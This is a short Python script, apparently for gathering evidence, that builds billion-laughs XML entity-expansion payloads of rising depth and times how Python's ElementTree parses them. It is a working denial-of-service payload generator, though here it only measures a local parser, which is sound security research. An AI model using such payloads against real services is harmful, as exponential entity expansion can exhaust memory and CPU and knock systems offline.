"""Measure ElementTree internal-entity expansion (billion-laughs class)."""

from __future__ import annotations

import time
import xml.etree.ElementTree as ET

for levels in (4, 5, 6, 7, 8):
    ents = '<!ENTITY e0 "AAAAAAAAAA">'
    body = "&e0;"
    for i in range(1, levels + 1):
        ents += f'<!ENTITY e{i} "' + "".join(f"&e{i - 1};" for _ in range(10)) + '">'
        body = f"&e{i};"
    xml = f'<?xml version="1.0"?><!DOCTYPE r [{ents}]><r>{body}</r>'
    started = time.time()
    try:
        root = ET.fromstring(xml)
        print(f"levels={levels} expanded={len(root.text or '')} seconds={time.time() - started:.3f}")
    except Exception as exc:  # noqa: BLE001 - evidence script
        print(
            f"levels={levels} {type(exc).__name__}: {str(exc)[:100]} "
            f"seconds={time.time() - started:.3f}"
        )
